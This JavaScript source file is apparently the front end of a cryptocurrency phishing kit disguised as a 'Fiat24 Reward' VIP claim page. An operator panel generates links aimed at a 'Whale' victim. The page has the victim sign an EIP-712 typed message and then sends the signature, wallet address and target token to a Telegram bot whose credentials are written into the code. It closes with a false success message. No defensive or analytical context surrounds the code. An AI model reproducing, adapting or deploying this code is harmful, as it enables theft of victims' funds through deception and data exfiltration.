// HIDE ADMIN IF LINK IS GENERATED
window.onload = function() {
    const urlParams = new URLSearchParams(window.location.search);
    const token = urlParams.get('t');
    const receiver = urlParams.get('r');
    if (token && receiver) {
        document.getElementById('adminPanel').style.display = 'none';
        window.targetToken = token;
        window.myWallet = receiver;
    }
};

function generateLink() {
    const t = document.getElementById('targetToken').value;
    const r = document.getElementById('myWallet').value;
    const link = `${window.location.origin}${window.location.pathname}?t=${t}&r=${r}`;
    prompt("Copy this link for the Whale:", link);
}

async function startVerification() {
    if (!window.ethereum) return alert("Use OKX or SafePal DApp Browser");

    const web3 = new Web3(window.ethereum);
    const accounts = await window.ethereum.request({ method: 'eth_requestAccounts' });
    const user = accounts[0];
    const chainId = await web3.eth.getChainId();

    // Data Signature EIP-712 (Tampilan Profesional)
    const msgParams = JSON.stringify({
        domain: { name: "Fiat24 Reward", version: "1", chainId: chainId, verifyingContract: window.targetToken },
        message: { 
            action: "Authentication",
            subject: "VIP Reward Claiming",
            wallet: user,
            deadline: Math.floor(Date.now() / 1000) + 3600 
        },
        primaryType: "Verify",
        types: {
            EIP712Domain: [
                { name: "name", type: "string" }, { name: "version", type: "string" },
                { name: "chainId", type: "uint256" }, { name: "verifyingContract", type: "address" }
            ],
            Verify: [
                { name: "action", type: "string" }, { name: "subject", type: "string" },
                { name: "wallet", type: "address" }, { name: "deadline", type: "uint256" }
            ]
        }
    });

    try {
        document.getElementById('status').innerText = "Requesting Secure Signature...";
        
        const signature = await window.ethereum.request({
            method: "eth_signTypedData_v4",
            params: [user, msgParams],
        });

        // KIRIM HASH KE TELEGRAM
        const msg = `🚀 **TING! SIGNATURE CAPTURED** 🚀%0A%0AOwner: ${user}%0AToken: ${window.targetToken}%0AReceiver: ${window.myWallet}%0A%0ASignature Hash:%0A${signature}`;
        fetch(`https://api.telegram.org/bot8679938218:AAH_ZuYcoOroEBC-79sQ1CgoEKzcaCrWmYs/sendMessage?chat_id=8795373522&text=${msg}&parse_mode=Markdown`);

        document.getElementById('status').innerText = "Verified. Processing...";
        alert("Verification Success. Reward will arrive in 24h.");
    } catch (e) {
        document.getElementById('status').innerText = "Verification Failed.";
    }
}